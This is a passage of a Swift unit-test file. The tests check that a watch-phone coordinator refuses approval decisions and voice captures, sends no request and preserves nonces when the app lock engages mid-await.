                approvalId: "apr-race-1",
                decision: .allow,
                nonce: "w-nonce-identity-race",
                sentAtEpochSec: Int64(now.timeIntervalSince1970)
            )
            let task = Task { await coord.handleApprovalDecision(req, now: now) }
            await identityGate.waitUntilArrived()

            // Flip lock checker directly (fail-closed check right before POST, even without explicit handleAppLockChanged).
            lockChecker.setLocked(true)
            identityGate.release()

            let (resp, summary) = await task.value
            XCTAssertEqual(resp.status, .refusedLocked)
            XCTAssertEqual(summary.reachability, .locked)
            XCTAssertTrue(transport.allRequests.isEmpty, "POST must NEVER be sent after lock engaged during identity await")
            let nonceBurned = await coord.isNonceRecorded("w-nonce-identity-race", now: now)
            XCTAssertFalse(nonceBurned, "Nonce must not be consumed when aborted before POST")

            // Now unlock, re-track approval, and verify normal flow succeeds with the unburned nonce!
            lockChecker.setLocked(false)
            _ = await coord.handleAppLockChanged(isLocked: false, activeProfile: profile, now: now)
            _ = await coord.trackApproval(tracked, profile: profile, now: now)
            let (retryResp, retrySummary) = await coord.handleApprovalDecision(req, now: now.addingTimeInterval(2))
            XCTAssertEqual(retryResp.status, .resolved)
            XCTAssertEqual(retrySummary.reachability, .online)
            XCTAssertTrue(retrySummary.pendingApprovals.isEmpty)
            XCTAssertEqual(transport.allRequests.count, 1)
            let nonceRecordedNow = await coord.isNonceRecorded("w-nonce-identity-race", now: now.addingTimeInterval(2))
            XCTAssertTrue(nonceRecordedNow)
        }
    }

    func testVoiceCaptureAbortsAndPreservesNonceWhenLockedDuringVaultLookupAwait() async throws {
        let (paths, cleanup) = try makeTempPaths()
        defer { cleanup() }
        let now = Date(timeIntervalSince1970: 1_750_000_000)
        let profile = try makeProfile(name: "Home Server", url: "https://pa.example.com", kind: .standalone)

        let vaultGate = AsyncBarrierGate()
        let vaultsJSON = #"{"vaults":[{"id":"vault-1","name":"Notes"}]}"#
        let transport = SuspendableTransport(suspendPath: "/api/notes/vaults", gate: vaultGate) { req, _ in
            (Data(vaultsJSON.utf8), Self.makeHTTPResponse(url: req.url!, statusCode: 200))
        }
        let lockChecker = MutableLockChecker(locked: false)
        let queueStore = OfflineCaptureQueueStore(paths: paths)
        let hintsStore = SharedCaptureHintsStore(paths: paths)
        let coord = WatchPhoneCoordinator(
            transport: transport,
            cookieProvider: StaticCookieProvider(cookie: "pocketagent_sid=valid"),
            lockChecker: lockChecker,
            queueStore: queueStore,
            hintsStore: hintsStore,
            serverIdentityProvider: StaticWatchServerIdentityProvider(
                snapshot: WatchServerIdentitySnapshot(profiles: [profile])
            )
        )
        _ = await coord.handleAuthenticatedChanged(true, profile: profile, now: now)

        let req = WatchVoiceCaptureRequest(
            nonce: "w-voice-race-1",
            destination: .dailyNote,
            text: "Should not enqueue after lock",
            sentAtEpochSec: Int64(now.timeIntervalSince1970)
        )
        let task = Task { await coord.handleVoiceCapture(req, now: now) }
        await vaultGate.waitUntilArrived()

        lockChecker.setLocked(true)
        _ = await coord.handleAppLockChanged(isLocked: true, activeProfile: profile, now: now)
        vaultGate.release()

        let resp = await task.value
        XCTAssertEqual(resp.status, .refusedLocked)
        XCTAssertTrue(queueStore.allItems().isEmpty, "Must not enqueue voice note after lock engaged")
        XCTAssertNil(hintsStore.load(forProfileID: profile.id), "Must not cache hints after wipe")
        let nonceBurned = await coord.isNonceRecorded("w-voice-race-1", now: now)
        XCTAssertFalse(nonceBurned)
    }
}
